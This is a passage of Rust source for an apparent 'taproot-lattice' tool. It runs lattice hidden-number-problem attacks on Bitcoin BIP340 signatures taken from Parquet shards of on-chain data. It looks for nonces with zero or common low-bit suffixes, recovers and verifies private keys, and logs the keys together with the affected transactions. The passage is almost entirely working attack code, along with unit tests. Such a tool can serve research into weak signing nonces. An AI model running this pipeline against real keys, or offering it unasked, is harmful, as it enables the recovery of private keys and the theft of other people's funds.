                "window skipped: key={} bias_type=zero_suffix bits={} m={} signed={} window={} reason=invalid-sample",
                key_id,
                bias_bits,
                window_m,
                signed,
                start
            );
            return None;
        }
        progress.attacks.fetch_add(1, Ordering::Relaxed);
        progress.last_start.store(start, Ordering::Relaxed);
        log::debug!(
            "window attack: key={} bias_type=zero_suffix bits={} m={} signed={} window={} dim={}",
            key_id,
            bias_bits,
            window_m,
            signed,
            start,
            window_m + 1
        );
        let window_started = Instant::now();
        let outcome = match backend::recover_candidates(n, x, &t, &a, &backend_cfg, signed) {
            Ok(candidates) => {
                log::debug!(
                    "window result: key={} bias_type=zero_suffix bits={} m={} signed={} window={} candidates={} elapsed_ms={}",
                    key_id,
                    bias_bits,
                    window_m,
                    signed,
                    start,
                    candidates.len(),
                    window_started.elapsed().as_millis()
                );
                for candidate in candidates {
                    if let Some(privkey) = verify_candidate(secp, n, &group.pubkey, &candidate) {
                        if progress.found.swap(true, Ordering::SeqCst) {
                            return None;
                        }
                        let window = &group.records[start..start + window_m];
                        let characterization = characterize_history(
                            &group.records,
                            bases,
                            &privkey,
                            n,
                            biases,
                            opts.x_calib,
                            bias_bits,
                        );
                        return Some(LatticeFinding {
                            pubkey: group.pubkey,
                            privkey,
                            bias_bits: characterization.bias_bits,
                            bias_type: characterization.bias_type,
                            bias_suffix: characterization.bias_suffix,
                            m: m_for_bias(characterization.bias_bits, opts.x_calib)
                                .unwrap_or(window_m),
                            stepping_window_index: start as u64,
                            height_start: characterization.height_start,
                            height_end: characterization.height_end,
                            txid_start: characterization.txid_start,
                            txid_end: characterization.txid_end,
                            sighash_type: window[0].sighash_type,
                            shard: group.shard,
                            history_signatures: group.records.len(),
                            biased_signatures: characterization.biased_signatures,
                        });
                    }
                    let rejected = progress.false_positives.fetch_add(1, Ordering::Relaxed) + 1;
                    log::debug!(
                        "candidate rejected: key={} bias_type=zero_suffix bits={} m={} signed={} window={} false_positives_total={}",
                        key_id,
                        bias_bits,
                        window_m,
                        signed,
                        start,
                        rejected
                    );
                }
                None
            }
            Err(err) => {
                log::debug!(
                    "window error: key={} bias_type=zero_suffix bits={} m={} signed={} window={} error={err:#}",
                    key_id,
                    bias_bits,
                    window_m,
                    signed,
                    start
                );
                progress.note_error(format!(
                    "bias_bits={bias_bits} window={start} signed={signed}: {err:#}"
                ));
                None
            }
        };
        progress.maybe_log(
            key_id,
            "zero_suffix",
            &suffix,
            bias_bits,
            window_m,
            signed,
            model_started,
        );
        outcome
    });
    let attacks = progress.attacks.load(Ordering::Relaxed);
    let false_positives = progress.false_positives.load(Ordering::Relaxed);
    log::debug!(
        "model done: key={} bias_type=zero_suffix bits={} m={} signed={} attacks={} false_positives={} elapsed_ms={}",
        key_id,
        bias_bits,
        window_m,
        signed,
        attacks,
        false_positives,
        model_started.elapsed().as_millis()
    );
    let error = if finding.is_some() {
        None
    } else {
        progress.take_error()
    };
    ModelOutcome {
        finding,
        attacks,
        false_positives,
        error,
    }
}

/// Attack every disjoint window of one fixed-common-suffix model concurrently.
#[allow(clippy::too_many_arguments)]
fn run_common_model(
    key_id: &str,
    group: &PendingGroup,
    bases: &[Option<(BigInt, BigInt)>],
    secp: &Secp256k1<All>,
    n: &BigInt,
    opts: &LatticeOptions,
    pattern: &CommonSuffix,
    window_m: usize,
    x: &BigInt,
    inv2b: &BigInt,
    starts: Vec<usize>,
    backend_cfg: BackendConfig,
) -> ModelOutcome {
    let bias_bits = pattern.bits;
    log::info!(
        "lattice model: key={} bias_type=common_suffix suffix={} bits={} m={} signed=false windows={} dim={} x_bits={} bkz_beta={} bkz_tours={} max_nodes={}",
        key_id,
        pattern.binary,
        bias_bits,
        window_m,
        starts.len(),
        window_m + 1,
        256 - bias_bits,
        backend_cfg.bkz_block_size,
        backend_cfg.max_tours,
        backend_cfg.max_nodes
    );
    let model_started = Instant::now();
    let progress = ModelProgress::new();
    let finding = starts.into_par_iter().find_map_any(|start| {
        if progress.found.load(Ordering::Relaxed) {
            return None;
        }
        let mut t = Vec::with_capacity(window_m);
        let mut a = Vec::with_capacity(window_m);
        let mut valid = true;
        for base in bases.iter().skip(start).take(window_m) {
            let Some((s, e)) = base else {
                valid = false;
                break;
            };
            let shifted = mod_n(&(s - &pattern.value), n);
            t.push(mod_n(&(e * inv2b), n));
            a.push(mod_n(&(shifted * inv2b), n));
        }
        if !valid {
            log::trace!(
                "window skipped: key={} bias_type=common_suffix suffix={} bits={} m={} window={} reason=invalid-sample",
                key_id,
                pattern.binary,
                bias_bits,
                window_m,
                start
            );
            return None;
        }
        progress.attacks.fetch_add(1, Ordering::Relaxed);
        progress.last_start.store(start, Ordering::Relaxed);
        log::debug!(
            "window attack: key={} bias_type=common_suffix suffix={} bits={} m={} signed=false window={} dim={}",
            key_id,
            pattern.binary,
            bias_bits,
            window_m,
            start,
            window_m + 1
        );
        let window_started = Instant::now();
        let outcome = match backend::recover_candidates(n, x, &t, &a, &backend_cfg, false) {
            Ok(candidates) => {
                log::debug!(
                    "window result: key={} bias_type=common_suffix suffix={} bits={} m={} window={} candidates={} elapsed_ms={}",
                    key_id,
                    pattern.binary,
                    bias_bits,
                    window_m,
                    start,
                    candidates.len(),
                    window_started.elapsed().as_millis()
                );
                for candidate in candidates {
                    if let Some(privkey) = verify_candidate(secp, n, &group.pubkey, &candidate) {
                        if progress.found.swap(true, Ordering::SeqCst) {
                            return None;
                        }
                        let window = &group.records[start..start + window_m];
                        let characterization = characterize_common_history(
                            &group.records,
                            bases,
                            &privkey,
                            n,
                            pattern,
                        );
                        return Some(LatticeFinding {
                            pubkey: group.pubkey,
                            privkey,
                            bias_bits: characterization.bias_bits,
                            bias_type: characterization.bias_type,
                            bias_suffix: characterization.bias_suffix,
                            m: m_for_bias(characterization.bias_bits, opts.x_calib)
                                .unwrap_or(window_m),
                            stepping_window_index: start as u64,
                            height_start: characterization.height_start,
                            height_end: characterization.height_end,
                            txid_start: characterization.txid_start,
                            txid_end: characterization.txid_end,
                            sighash_type: window[0].sighash_type,
                            shard: group.shard,
                            history_signatures: group.records.len(),
                            biased_signatures: characterization.biased_signatures,
                        });
                    }
                    let rejected = progress.false_positives.fetch_add(1, Ordering::Relaxed) + 1;
                    log::debug!(
                        "candidate rejected: key={} bias_type=common_suffix suffix={} bits={} m={} window={} false_positives_total={}",
                        key_id,
                        pattern.binary,
                        bias_bits,
                        window_m,
                        start,
                        rejected
                    );
                }
                None
            }
            Err(err) => {
                log::debug!(
                    "window error: key={} bias_type=common_suffix suffix={} bits={} m={} window={} error={err:#}",
                    key_id,
                    pattern.binary,
                    bias_bits,
                    window_m,
                    start
                );
                progress.note_error(format!(
                    "bias_suffix={} bits={bias_bits} window={start}: {err:#}",
                    pattern.binary
                ));
                None
            }
        };
        progress.maybe_log(
            key_id,
            "common_suffix",
            &pattern.binary,
            bias_bits,
            window_m,
            false,
            model_started,
        );
        outcome
    });
    let attacks = progress.attacks.load(Ordering::Relaxed);
    let false_positives = progress.false_positives.load(Ordering::Relaxed);
    log::debug!(
        "model done: key={} bias_type=common_suffix suffix={} bits={} m={} attacks={} false_positives={} elapsed_ms={}",
        key_id,
        pattern.binary,
        bias_bits,
        window_m,
        attacks,
        false_positives,
        model_started.elapsed().as_millis()
    );
    let error = if finding.is_some() {
        None
    } else {
        progress.take_error()
    };
    ModelOutcome {
        finding,
        attacks,
        false_positives,
        error,
    }
}

struct HistoryCharacterization {
    bias_bits: u32,
    bias_type: &'static str,
    bias_suffix: String,
    biased_signatures: usize,
    height_start: u32,
    height_end: u32,
    txid_start: [u8; 32],
    txid_end: [u8; 32],
}

/// Reconstruct every nonce in the key's history and describe the zero-suffix
/// bias from the recovered secret, rather than from the window that happened to
/// recover it. BIP340 can negate a nonce, so a value is considered a signed
/// multiple of `2^b` when either `k` or `n-k` has `b` trailing zero bits.
fn characterize_history(
    records: &[Record],
    bases: &[Option<(BigInt, BigInt)>],
    privkey: &[u8; 32],
    n: &BigInt,
    biases: &[u32],
    x_calib: f64,
    attack_bias: u32,
) -> HistoryCharacterization {
    let d = BigInt::from_bytes_be(Sign::Plus, privkey);
    let trailing: Vec<u32> = records
        .iter()
        .zip(bases)
        .map(|(_, base)| {
            let Some((s, e)) = base else {
                return 0;
            };
            let k = mod_n(&(s - &(e * &d)), n);
            nonce_trailing_zeros(&k, n)
        })
        .collect();

    let count_at = |bias: u32| trailing.iter().filter(|&&bits| bits >= bias).count();
    let mut chosen = attack_bias;
    let mut chosen_count = count_at(attack_bias);
    for (bias, m) in scheduled_biases(biases, x_calib) {
        let count = count_at(bias);
        if count >= m && (bias > chosen || (bias == chosen && count > chosen_count)) {
            chosen = bias;
            chosen_count = count;
        }
    }

    let mut first = None;
    let mut last = None;
    let mut height_start = u32::MAX;
    let mut height_end = 0u32;
    for (index, (&bits, record)) in trailing.iter().zip(records).enumerate() {
        if bits < chosen {
            continue;
        }
        first.get_or_insert(index);
        last = Some(index);
        height_start = min(height_start, record.height);
        height_end = height_end.max(record.height);
    }

    let (txid_start, txid_end, height_start, height_end) = match (first, last) {
        (Some(first), Some(last)) => (
            records[first].txid,
            records[last].txid,
            height_start,
            height_end,
        ),
        _ => (
            records.first().map_or([0u8; 32], |r| r.txid),
            records.last().map_or([0u8; 32], |r| r.txid),
            records.first().map_or(0, |r| r.height),
            records.last().map_or(0, |r| r.height),
        ),
    };

    HistoryCharacterization {
        bias_bits: chosen,
        bias_type: jsonl::BIAS_TYPE_ZERO,
        bias_suffix: "0".repeat(chosen as usize),
        biased_signatures: chosen_count,
        height_start,
        height_end,
        txid_start,
        txid_end,
    }
}

/// Reconstruct every nonce in the key's history and count exact matches of a
/// common low-bit suffix `k mod 2^b == c`. Unlike zero-suffix characterization,
/// this does not also match `n-k`: the effective signing nonce has a single
/// residue, and mirroring it would confuse `000001` with `000000` because
/// secp256k1's order is `1 mod 2^6`.
fn characterize_common_history(
    records: &[Record],
    bases: &[Option<(BigInt, BigInt)>],
    privkey: &[u8; 32],
    n: &BigInt,
    pattern: &CommonSuffix,
) -> HistoryCharacterization {
    let d = BigInt::from_bytes_be(Sign::Plus, privkey);
    let modulus = BigInt::one() << pattern.bits;
    let mut biased_signatures = 0usize;
    let mut first = None;
    let mut last = None;
    let mut height_start = u32::MAX;
    let mut height_end = 0u32;
    for (index, base) in bases.iter().enumerate() {
        let Some((s, e)) = base else {
            continue;
        };
        let k = mod_n(&(s - &(e * &d)), n);
        let residue = &k % &modulus;
        if residue != pattern.value {
            continue;
        }
        biased_signatures += 1;
        first.get_or_insert(index);
        last = Some(index);
        let record = &records[index];
        height_start = min(height_start, record.height);
        height_end = height_end.max(record.height);
    }

    let (txid_start, txid_end, height_start, height_end) = match (first, last) {
        (Some(first), Some(last)) => (
            records[first].txid,
            records[last].txid,
            height_start,
            height_end,
        ),
        _ => (
            records.first().map_or([0u8; 32], |r| r.txid),
            records.last().map_or([0u8; 32], |r| r.txid),
            records.first().map_or(0, |r| r.height),
            records.last().map_or(0, |r| r.height),
        ),
    };

    HistoryCharacterization {
        bias_bits: pattern.bits,
        bias_type: jsonl::BIAS_TYPE_COMMON,
        bias_suffix: pattern.binary.clone(),
        biased_signatures,
        height_start,
        height_end,
        txid_start,
        txid_end,
    }
}

fn nonce_trailing_zeros(k: &BigInt, n: &BigInt) -> u32 {
    if k.is_zero() {
        return 256;
    }
    let negated = n - k;
    trailing_zero_bits(k).max(trailing_zero_bits(&negated))
}

fn trailing_zero_bits(value: &BigInt) -> u32 {
    if value.is_zero() {
        return 256;
    }
    let (_, bytes) = value.to_bytes_le();
    let mut zeros = 0u32;
    for byte in bytes {
        if byte == 0 {
            zeros += 8;
        } else {
            zeros += byte.trailing_zeros();
            break;
        }
    }
    zeros.min(255)
}

fn window_starts(len: usize, m: usize, stepping: bool) -> Vec<usize> {
    if m > len {
        return Vec::new();
    }
    if !stepping {
        return vec![0];
    }
    // Section III-E partitions the history into disjoint windows
    // [0,m), [m,2m), ...; a trailing partial window is not attacked.
    (0..len / m).map(|index| index * m).collect()
}

fn sample_base(record: &Record, n: &BigInt) -> Option<(BigInt, BigInt)> {
    let mut s_bytes = [0u8; 32];
    s_bytes.copy_from_slice(&record.sig[32..64]);
    let s = BigInt::from_bytes_be(Sign::Plus, &s_bytes);
    if &s >= n {
        return None;
    }
    let mut r_x = [0u8; 32];
    r_x.copy_from_slice(&record.sig[..32]);
    let e_scalar = challenge(&r_x, &record.pubkey, &record.sighash_e);
    let e_bytes = scalar_to_bytes(&e_scalar);
    let e = BigInt::from_bytes_be(Sign::Plus, &e_bytes);
    if e.is_zero() {
        None
    } else {
        Some((s, e))
    }
}

fn verify_candidate(
    secp: &Secp256k1<All>,
    n: &BigInt,
    q_x: &[u8; 32],
    candidate: &BigInt,
) -> Option<[u8; 32]> {
    if candidate.is_zero() || candidate >= n {
        return None;
    }
    let d_bytes = big_to_32(candidate)?;
    let secret = SecretKey::from_slice(&d_bytes).ok()?;
    let public = PublicKey::from_secret_key(secp, &secret);
    let xonly = XOnlyPublicKey::from_slice(q_x).ok()?;
    let target = PublicKey::from_x_only_public_key(xonly, Parity::Even);
    if public == target {
        return Some(d_bytes);
    }
    let neg = n - candidate;
    let neg_bytes = big_to_32(&neg)?;
    let neg_secret = SecretKey::from_slice(&neg_bytes).ok()?;
    let neg_public = PublicKey::from_secret_key(secp, &neg_secret);
    if neg_public == target {
        Some(neg_bytes)
    } else {
        None
    }
}

fn big_to_32(value: &BigInt) -> Option<[u8; 32]> {
    if value.is_negative() || value.bits() > 256 {
        return None;
    }
    let (_, bytes) = value.to_bytes_be();
    if bytes.len() > 32 {
        return None;
    }
    let mut out = [0u8; 32];
    out[32 - bytes.len()..].copy_from_slice(&bytes);
    Some(out)
}

fn mod_n(x: &BigInt, n: &BigInt) -> BigInt {
    let r = x % n;
    if r < BigInt::zero() {
        r + n
    } else {
        r
    }
}

fn inv_mod(a: &BigInt, n: &BigInt) -> Result<BigInt> {
    let eg = a.extended_gcd(n);
    if !eg.gcd.is_one() {
        bail!("inverse does not exist");
    }
    Ok(mod_n(&eg.x, n))
}

struct ShardFile {
    path: PathBuf,
    shard: Option<u16>,
}

fn discover_shards(input: &Path) -> Result<Vec<ShardFile>> {
    let paths = discover_input_files(input)?;
    let mut files = Vec::with_capacity(paths.len());
    for path in paths {
        let shard = path
            .file_name()
            .and_then(|name| name.to_str())
            .and_then(shard_index_from_name);
        files.push(ShardFile { path, shard });
    }
    files.sort_by(|a, b| match (a.shard, b.shard) {
        (Some(x), Some(y)) => x.cmp(&y).then_with(|| a.path.cmp(&b.path)),
        _ => a.path.cmp(&b.path),
    });
    Ok(files)
}

fn shard_index_from_name(name: &str) -> Option<u16> {
    let stem = name.strip_prefix("shard_")?.strip_suffix(".parquet")?;
    stem.parse().ok()
}

fn for_each_raw_keypath_batch<F>(
    files: &[ShardFile],
    skip_before: Option<u16>,
    mut callback: F,
) -> Result<ReaderStats>
where
    F: FnMut(usize, Vec<Record>) -> Result<()>,
{
    let mut stats = ReaderStats::default();
    for (file_index, shard_file) in files.iter().enumerate() {
        if let (Some(skip_before), Some(shard)) = (skip_before, shard_file.shard) {
            if shard < skip_before {
                continue;
            }
        }
        let file = File::open(&shard_file.path)
            .with_context(|| format!("opening Parquet input {}", shard_file.path.display()))?;
        let builder = ParquetRecordBatchReaderBuilder::try_new(file).with_context(|| {
            format!(
                "reading Parquet metadata from {}",
                shard_file.path.display()
            )
        })?;
        let schema = builder.schema().clone();
        crate::verify::validate_schema(&schema)
            .with_context(|| format!("unexpected schema in {}", shard_file.path.display()))?;
        let reader = builder
            .with_batch_size(READ_BATCH_SIZE)
            .build()
            .with_context(|| {
                format!("building Parquet reader for {}", shard_file.path.display())
            })?;
        for batch in reader {
            let batch = batch
                .with_context(|| format!("reading batch from {}", shard_file.path.display()))?;
            let records = crate::verify::batch_records(&batch)
                .with_context(|| format!("decoding batch from {}", shard_file.path.display()))?;
            stats.rows_read += records.len() as u64;
            let keypath: Vec<Record> = records
                .into_iter()
                .filter(|record| record.is_keypath)
                .collect();
            if keypath.is_empty() {
                continue;
            }
            stats.keypath_records += keypath.len() as u64;
            callback(file_index, keypath)?;
        }
    }
    Ok(stats)
}

/// First pass: identify public keys whose records are not one contiguous run
/// in one file. These are the only keys that need to be pooled across files;
/// all other keys can still be streamed with bounded memory.
fn scan_pooled_keys(files: &[ShardFile], skip_before: Option<u16>) -> Result<HashSet<[u8; 32]>> {
    let mut runs: HashMap<[u8; 32], u32> = HashMap::new();
    let mut last: Option<([u8; 32], usize)> = None;
    for_each_raw_keypath_batch(files, skip_before, |file_index, records| {
        for record in records {
            if last != Some((record.pubkey, file_index)) {
                *runs.entry(record.pubkey).or_insert(0) += 1;
            }
            last = Some((record.pubkey, file_index));
        }
        Ok(())
    })?;
    Ok(runs
        .into_iter()
        .filter(|(_, count)| *count > 1)
        .map(|(pubkey, _)| pubkey)
        .collect())
}

fn for_each_keypath_batch<F>(
    files: &[ShardFile],
    skip_before: Option<u16>,
    verify_secp: &Secp256k1<VerifyOnly>,
    mut callback: F,
) -> Result<(ReaderStats, u64)>
where
    F: FnMut(Vec<Record>) -> Result<()>,
{
    let mut invalid_records = 0u64;
    let mut delivered = 0u64;
    let mut stats = for_each_raw_keypath_batch(files, skip_before, |_file_index, records| {
        let keypath: Vec<Record> = records
            .into_iter()
            .filter(|record| {
                if crate::extract::verify_bip340(
                    verify_secp,
                    &record.pubkey,
                    &record.sig,
                    &record.sighash_e,
                ) {
                    true
                } else {
                    invalid_records += 1;
                    false
                }
            })
            .collect();
        delivered += keypath.len() as u64;
        if keypath.is_empty() {
            return Ok(());
        }
        callback(keypath)
    })?;
    stats.keypath_records = delivered;
    Ok((stats, invalid_records))
}

pub fn format_lattice_summary(summary: &LatticeSummary) -> String {
    let mut out = String::new();
    out.push_str("=== taproot-lattice fixed-suffix HNP ===\n");
    out.push_str(&format!(
        "rows read:                  {}\n",
        summary.rows_read
    ));
    out.push_str(&format!(
        "key-path records:           {}\n",
        summary.keypath_records
    ));
    out.push_str(&format!(
        "invalid key-path rows:      {}\n",
        summary.invalid_records
    ));
    out.push_str(&format!(
        "keys processed:             {}\n",
        summary.keys_processed
    ));
    out.push_str(&format!(
        "keys attacked:              {}\n",
        summary.keys_attacked
    ));
    out.push_str(&format!(
        "short keys skipped:         {}\n",
        summary.skipped_short
    ));
    out.push_str(&format!(
        "resume keys skipped:        {}\n",
        summary.skipped_resume
    ));
    out.push_str(&format!(
        "verified keys written:      {}\n",
        summary.findings
    ));
    out.push_str(&format!(
        "false-positive candidates:  {}\n",
        summary.false_positives
    ));
    out.push_str(&format!(
        "lattice attacks:            {}\n",
        summary.attacks
    ));
    out.push_str(&format!(
        "failed keys:                {}\n",
        summary.failed_keys
    ));
    out.push_str(&format!(
        "elapsed:                    {:.1}s\n",
        summary.elapsed.as_secs_f64()
    ));
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn thresholds_match_the_specification() {
        let x = LatticeOptions::default().x_calib;
        assert_eq!(m_for_bias(6, x), Some(52));
        assert_eq!(m_for_bias(7, x), Some(44));
        assert_eq!(m_for_bias(8, x), Some(37));
        assert_eq!(m_for_bias(1, x), None);
        assert_eq!(m_for_bias(2, 2.0), None);
    }

    #[test]
    fn stepping_windows_are_disjoint_and_uncapped() {
        assert_eq!(window_starts(200, 37, true), vec![0, 37, 74, 111, 148]);
        assert_eq!(window_starts(200, 37, false), vec![0]);
        assert!(window_starts(36, 37, true).is_empty());
    }

    #[test]
    fn duplicate_thresholds_keep_the_smallest_recoverable_bias() {
        let x = LatticeOptions::default().x_calib;
        assert_eq!(
            scheduled_biases(&[6, 7, 8], x),
            vec![(8, 37), (7, 44), (6, 52)]
        );
        // Both 30 and 31 map to m = 9; the smaller bias covers the larger one.
        assert_eq!(scheduled_biases(&[31, 30], x), vec![(30, 9)]);
    }

    #[test]
    fn common_suffix_patterns_parse_validate_and_deduplicate() {
        let pattern = parse_common_suffix("000001").unwrap();
        assert_eq!(pattern.bits, 6);
        assert_eq!(pattern.value, BigInt::one());
        assert_eq!(pattern.binary, "000001");
        assert!(!pattern.is_zero());
        assert!(parse_common_suffix("000000").unwrap().is_zero());

        let parsed = parse_common_suffixes(&[
            "000001".to_string(),
            "0011".to_string(),
            "000001".to_string(),
        ])
        .unwrap();
        assert_eq!(parsed.len(), 2);
        assert_eq!(parsed[0].bits, 4);
        assert_eq!(parsed[0].value, BigInt::from(3u8));
        assert_eq!(parsed[1].binary, "000001");

        let x = LatticeOptions::default().x_calib;
        let scheduled =
            scheduled_common_suffixes(&parsed, x).expect("valid nonzero common suffixes");
        assert_eq!(scheduled.len(), 2);
        assert_eq!(scheduled[0].pattern.binary, "000001");
        assert_eq!(scheduled[0].m, 52);

        assert!(parse_common_suffix("").is_err());
        assert!(parse_common_suffix("002").is_err());
        assert!(parse_common_suffix(&"1".repeat(256)).is_err());
    }

    #[test]
    fn default_options_include_common_suffix_000001() {
        assert_eq!(
            LatticeOptions::default().bias_suffixes,
            vec!["000001".to_string()]
        );
    }

    #[test]
    fn common_history_characterization_requires_exact_residue() {
        let n = BigInt::one() << 80u32;
        let d = BigInt::from(7u8);
        let mut records = Vec::new();
        let mut bases = Vec::new();
        for i in 0..100u32 {
            let nonce = if i < 60 {
                (BigInt::from(i + 1) << 6u32) + BigInt::one()
            } else {
                BigInt::from(i + 1) << 6u32
            };
            let s = mod_n(&(&nonce + &d), &n);
            records.push(Record {
                pubkey: [9u8; 32],
                sig: [0u8; 64],
                sighash_e: [0u8; 32],
                sighash_type: 0,
                txid: txid(i),
                input_index: 0,
                height: i,
                block_time: 0,
                is_keypath: true,
                shard: 0,
            });
            bases.push(Some((s, BigInt::one())));
        }
        let privkey = big_to_32(&d).unwrap();
        let pattern = parse_common_suffix("000001").unwrap();
        let characterization =
            characterize_common_history(&records, &bases, &privkey, &n, &pattern);
        assert_eq!(characterization.bias_bits, 6);
        assert_eq!(characterization.bias_type, jsonl::BIAS_TYPE_COMMON);
        assert_eq!(characterization.bias_suffix, "000001");
        assert_eq!(characterization.biased_signatures, 60);
        assert_eq!(characterization.height_start, 0);
        assert_eq!(characterization.height_end, 59);
        assert_eq!(characterization.txid_start, txid(0));
        assert_eq!(characterization.txid_end, txid(59));
    }

    #[test]
    fn history_characterization_uses_every_recovered_nonce() {
        let n = BigInt::one() << 80u32;
        let d = BigInt::from(7u8);
        let mut records = Vec::new();
        let mut bases = Vec::new();
        for i in 0..100u32 {
            let nonce = if i < 60 {
                (BigInt::one() << 6u32) * BigInt::from(i + 1)
            } else {
                BigInt::from(2 * i + 1)
            };
            let s = mod_n(&(&nonce + &d), &n);
            records.push(Record {
                pubkey: [9u8; 32],
                sig: [0u8; 64],
                sighash_e: [0u8; 32],
                sighash_type: 0,
                txid: txid(i),
                input_index: 0,
                height: i,
                block_time: 0,
                is_keypath: true,
                shard: 0,
            });
            bases.push(Some((s, BigInt::one())));
        }
        let privkey = big_to_32(&d).unwrap();
        let x = LatticeOptions::default().x_calib;
        let characterization = characterize_history(&records, &bases, &privkey, &n, &[6], x, 6);
        assert_eq!(characterization.bias_bits, 6);
        assert_eq!(characterization.biased_signatures, 60);
        assert_eq!(characterization.height_start, 0);
        assert_eq!(characterization.height_end, 59);
        assert_eq!(characterization.txid_start, txid(0));
        assert_eq!(characterization.txid_end, txid(59));
    }

    fn txid(index: u32) -> [u8; 32] {
        let mut out = [0u8; 32];
        out[..4].copy_from_slice(&index.to_be_bytes());
        out
    }

    #[test]
    fn threshold_formula_uses_the_curve_order_not_a_hardcoded_256() {
        let order_128 = BigInt::one() << 128u32;
        let x = LatticeOptions::default().x_calib;
        assert_eq!(m_for_bias_with_order(6, x, &order_128), Some(26));
        assert_eq!(m_for_bias(6, x), Some(52));
    }

    #[test]
    fn bigint_bytes_are_big_endian_and_padded() {
        let mut value = BigInt::from(1u8);
        value <<= 248;
        let bytes = big_to_32(&value).unwrap();
        assert_eq!(bytes[0], 1);
        assert!(bytes[1..].iter().all(|b| *b == 0));
        assert!(big_to_32(&(BigInt::one() << 256)).is_none());
        assert!(big_to_32(&-BigInt::one()).is_none());
    }

    #[test]
    fn shard_names_are_parsed() {
        assert_eq!(shard_index_from_name("shard_07.parquet"), Some(7));
        assert_eq!(shard_index_from_name("other_07.parquet"), None);
    }
}
